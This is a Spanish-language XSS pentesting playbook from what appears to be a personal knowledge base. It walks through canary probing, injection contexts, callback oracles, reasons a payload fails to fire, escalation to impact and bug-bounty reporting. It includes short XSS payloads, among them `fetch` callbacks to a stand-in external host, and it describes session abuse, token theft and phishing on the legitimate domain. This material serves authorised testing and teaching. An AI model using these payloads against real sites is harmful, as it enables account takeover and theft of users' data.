---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XSS
  - Tipo/Playbook
Descripción: "El procedimiento de principio a fin: canario antes que payload, el contexto que decide todo, el oráculo correcto y las ocho causas de que «no ejecute»"
Fecha de actualización: 2026-12-29
Nota previa: "[[13 - Prevención de XSS]]"
Nota siguiente:
Area: "[[XSS.base|XSS]]"
---

Las notas de este sub-tema explican cada pieza; ésta las encadena en el orden en que se usan contra un objetivo real. Tres reglas deciden casi todo el resultado:

1. <mark style="background: #ADCCFFA6;">**Canario antes que payload.**</mark> Lanzar `<script>alert(1)</script>` de primeras desperdicia información: si falla, no sabes por qué. Un canario alfanumérico te da el mapa de reflejos; un canario de caracteres te da el filtro. Las dos cosas antes de escribir un solo payload.
2. **El contexto manda sobre el payload.** Dónde aterriza tu entrada decide qué ejecuta. Equivocarse de contexto es <mark style="background: #FF5582A6;">la causa número uno de concluir «no es vulnerable» cuando sí lo es</mark>.
3. **El `alert` no es el hallazgo.** Es el primitivo. El hallazgo es lo que el origen puede hacer, y eso se decide en la fase de impacto, no en la de descubrimiento.

# El flujo

```mermaid
flowchart TD
    A["1 · Mapear superficie<br/>parámetros · cabeceras · ficheros · exportaciones"] --> B["2 · Canario de localización<br/>zq1canaryzq1"]
    B --> C{"¿Se refleja?"}
    C -->|"No, en ninguna vista"| BL["Siembra para blind<br/>y pasa al siguiente"]
    C -->|"Sí, en N sitios"| D["3 · Canario de caracteres<br/>por cada reflejo"]
    D --> E{"¿Qué sobrevive?"}
    E -->|"Nada"| X["Reflejo cerrado.<br/>Siguiente reflejo"]
    E -->|"Algo"| F["4 · Fijar el contexto<br/>y construir el payload mínimo"]
    F --> G["5 · Elegir el oráculo<br/>callback de red, no alert"]
    G --> H{"¿Ejecuta?"}
    H -->|"No"| FN["Las 8 causas<br/>solo una es 'no hay XSS'"]
    H -->|"Sí"| I["6 · Impacto<br/>sesión · acción · phishing · pivote"]
    FN --> F
    I --> R["7 · Reporte"]
    style F fill:#ffb86c
    style FN fill:#ff5582,color:#fff
    style R fill:#8000e1,color:#fff
```

# Señales

Lo que devuelve el reflejo, carácter a carácter. <mark style="background: #ADCCFFA6;">Esta tabla es el resultado del canario de caracteres `zq1'"<>&/\`=(){}zq1`, y es lo que decide el payload</mark>.

| Lo que ves en la respuesta | Qué significa | A dónde va |
| - | - | - |
| Todo crudo | <mark style="background: #FF5582A6;">contexto abierto</mark> | construye el payload de ese contexto y ya |
| `&lt;` `&gt;` pero `"` crudo | HTML codificado, comillas no | explotable **dentro de un atributo**, no en el cuerpo |
| `"` → `&quot;` pero `<` crudo | lo contrario | explotable en el cuerpo, no en atributo |
| Todo codificado | ese reflejo está cerrado | pasa al siguiente reflejo, no al siguiente payload |
| El carácter **desaparece** sin codificar | filtro que **elimina**, no codifica | candidato a bypass por anidamiento → [[07 - Evasión y ofuscación de XSS\|evasión]] |
| La petición se bloquea entera con `403` | WAF, no codificación | problema distinto: huella de petición, no payload |
| Consola: `Refused to execute inline script because it violates the following Content Security Policy directive` | <mark style="background: #FFB86CA6;">hay inyección **y** hay CSP</mark> | es un hallazgo distinto, no un no-hallazgo |
| El canario aparece **más veces** de las que enviaste | varios reflejos del mismo parámetro | cada uno tiene su contexto: trátalos por separado |
| El canario no vuelve en esta vista pero sí en otra | se almacenó | [[01 - XSS Almacenado\|almacenado]]: mira exportaciones, emails y paneles |
| El canario no vuelve en ninguna vista accesible | puede estar en una interfaz interna | [[06 - Blind XSS\|blind]]: siembra callback y sigue |
| El payload llega **cortado** | límite de longitud del campo | uno corto: `<svg onload=fetch('//x.yz')>` |
| Desaparece `script` o `on` pero el resto pasa | filtro **parcial** | toca evasión, no rendirse |

> [!danger]+ Sin control, no hay oráculo
> Dos controles, y el segundo es el que casi nadie hace. **Uno**: el canario de localización antes que nada — sin el mapa de reflejos estás probando a ciegas. **Dos**: <mark style="background: #FF5582A6;">elige bien el oráculo</mark>. `alert(window.origin)` falla en iframes cross-origin, en sandbox sin `allow-modals` y en headless; `print()` sobrevive a algunos bloqueos; `console.log` se ve en DevTools sin UI; `document.title='xss'` es observable sin consola. Para cualquier cosa que no sea un lab, **`fetch('//x.yz/?o='+origin)`**: es el único que funciona en todo contexto —generadores de PDF, bots de previsualización— y además te dice desde dónde ejecutó.

# 1 · Mapear la superficie, incluida la que no se navega

Lo que no aparece navegando y casi nadie prueba:

| Superficie | Por qué se olvida |
| - | - |
| Parámetros no enlazados (`?debug=`, `?lang=`, `?redirect=`) | hay que sacarlos por fuzzing o de URLs históricas |
| **Fragmento** (`#...`) | no llega al servidor: solo aparece en [[03 - XSS basado en DOM\|DOM XSS]] |
| Cabeceras (`Referer`, `User-Agent`, `X-Forwarded-Host`, `Origin`, cookies) | nadie las piensa como entrada de usuario |
| **Nombre** del fichero subido y metadatos EXIF | se validan extensión y tamaño, casi nunca el nombre |
| **SVG** subidos | es XML con `<script>` legítimo: si se sirve inline o con `Content-Type: image/svg+xml` en el mismo origen, ejecuta |
| Renderizadores de **Markdown** | `[x](javascript:alert(1))`, HTML inline, referencias de imagen |
| **Generadores de PDF** server-side | Chromium renderizando tu HTML → [[07 - Playbook de PDF Injection\|PDF Injection]] |
| **Exportaciones** (CSV, XLSX) y plantillas de **email** | otra ruta de código, sin la codificación de la vista web |
| Páginas de **error** del servidor y del framework | fuera del sistema de plantillas que codifica |
| Paneles **internos** | nunca los ves: [[06 - Blind XSS\|blind XSS]] |

# 2-3 · Los dos canarios

```text
zq1canaryzq1            ← localización: ¿cuántos reflejos y dónde?
zq1'"<>&/`=(){}zq1      ← caracteres: ¿cuál sobrevive en cada reflejo?
```

El primero en **cada** parámetro, buscando **todas** sus apariciones. El segundo sobre **cada reflejo encontrado**, comparando enviado contra recibido carácter a carácter. La tabla de § Señales traduce el resultado.

# 4 · Fijar el contexto

<mark style="background: #8000E1A6;">El payload no se elige por la vulnerabilidad, se elige por el estado del tokenizador HTML donde cae tu entrada</mark>. El modelo completo de estados y cómo se escapa de cada uno está en [[04 - Contextos de inyección y el parser HTML|contextos de inyección]], y es el mismo razonamiento que gobierna [[00 - Introducción a Command Injection|command injection]].

Y si necesitas que dispare sin que nadie haga nada: `onload`, `onerror`, `autofocus onfocus`, `ontoggle` — nunca `onclick`/`onmouseover` para una PoC.

# 5 · Cuando «no ejecuta»

> [!danger]+ Ocho causas, y solo una es «no hay XSS»
> 1. **Contexto equivocado** — la número uno.
> 2. **Oráculo bloqueado** — ejecutó, pero el `alert` estaba suprimido o no había nadie mirando.
> 3. **Truncamiento** — límite de longitud; prueba un payload corto.
> 4. **Filtro parcial** — se eliminó una parte y lo demás pasó.
> 5. **CSP** — se cargó y el navegador se negó. <mark style="background: #FFB86CA6;">Es un hallazgo distinto</mark>, no un no-hallazgo.
> 6. **Requiere interacción** — cambia a eventos que disparan solos.
> 7. **Ejecuta en otro sitio** — es blind.
> 8. **El reflejo está en otra vista** — se almacenó y se renderiza sin codificar en otra página.
>
> Casi todas se diagnostican **abriendo la consola del navegador**.

# 6 · Del primitivo al impacto

Por orden de valor, y la decisión no es obvia:

1. **Usar la sesión en vez de robarla.** <mark style="background: #FF5582A6;">`HttpOnly` frena el robo, no el abuso</mark>: desde el origen puedes ejecutar acciones autenticadas sin ver nunca la cookie → [[11 - Robo de sesión\|robo de sesión]].
2. **Acción con efecto** — cambiar el email, añadir una clave, elevar el rol. Suele valer más que cualquier exfiltración.
3. **Material de sesión que sí se puede leer** — tokens en `localStorage`, JWT en el cuerpo, claves de API en el JS.
4. **Phishing en el dominio legítimo** — <mark style="background: #8000E1A6;">elimina todas las señales que delatan un phishing</mark>, y abre el abuso del gestor de contraseñas → [[10 - Phishing\|phishing]].
5. **Pivote** — si el XSS cae en un panel interno, el origen alcanza lo que ese panel alcanza.
6. **Defacing** solo como prueba visual, nunca como el hallazgo → [[09 - Defacing\|defacing]].

# 7 · Reporte

| Pieza | Por qué se pide |
| - | - |
| El reflejo exacto: parámetro, vista y **contexto** | sin el contexto, el triador no reproduce |
| Payload mínimo que ejecuta | uno corto y legible vale más que uno espectacular |
| El oráculo usado y por qué | si usaste callback de red, dilo: explica por qué no hay captura de `alert` |
| A quién afecta y cómo llega | decide reflejado vs almacenado, y la severidad entera |
| La acción autenticada demostrada | es lo que sube de «ejecuta JS» a impacto real |
| CSP presente y qué directiva | cambia la explotabilidad y es recomendación propia |

> [!warning]+ Antes de enviarlo
> Un `alert(1)` sin impacto demostrado es el duplicado más común del mundo. Y si el programa prohíbe escáneres automáticos, un hallazgo que huela a salida de escáner se cierra solo. Formato y severidad: `Red Team/Pentesting/11 - Documentación y reporting/06 - Cómo redactar un hallazgo.md`.

# Criterio de abandono

- Canario de localización en todos los parámetros, cabeceras y ficheros, **sin un solo reflejo** en ninguna vista accesible → siembra para blind y pasa al siguiente endpoint. No gastes payloads donde el canario no llega.
- Todos los reflejos devuelven el canario de caracteres **completamente codificado** → el sub-tema está cerrado en esa superficie. <mark style="background: #FFB8EBA6;">Ojo: eso no cierra el DOM XSS</mark>, que no pasa por el servidor — mira *sources* y *sinks* en el cliente antes de irte.
- Ejecuta pero hay CSP que lo bloquea → no es abandono, es **cambio de hallazgo**: reporta la inyección con la CSP como mitigación parcial, y mira si la directiva tiene un bypass (`unsafe-eval`, dominio permitido con JSONP).
- Filtro parcial que no cede tras agotar [[07 - Evasión y ofuscación de XSS|evasión]] → anota qué se eliminó exactamente. Esa lista es lo que permite volver cuando cambie el filtro.
- El `alert` entra pero no encuentras ninguna acción con efecto ni material de sesión legible → reporta el primitivo con su techo real. No lo infles: el impacto es lo que decide si pagan.
- La superficie se agotó en la aplicación visible → quedan las rutas de código paralelas: exportaciones, emails, PDF, páginas de error. Casi nunca comparten la codificación de la vista web.

> [!info]+ Notas que sostienen cada paso
> [[00 - Introducción a XSS|00 · qué hereda el origen]] · [[01 - XSS Almacenado|01 · almacenado]] · [[02 - XSS Reflejado|02 · reflejado]] · [[03 - XSS basado en DOM|03 · DOM]] · [[04 - Contextos de inyección y el parser HTML|04 · contextos]] · [[05 - Descubrimiento de XSS|05 · descubrimiento]] · [[06 - Blind XSS|06 · blind]] · [[07 - Evasión y ofuscación de XSS|07 · evasión]] · [[08 - Herramientas para XSS|08 · arsenal]] · [[09 - Defacing|09 · defacing]] · [[10 - Phishing|10 · phishing]] · [[11 - Robo de sesión|11 · sesión]] · [[12 - Detección y telemetría de XSS|12 · telemetría]] · [[13 - Prevención de XSS|13 · prevención]].
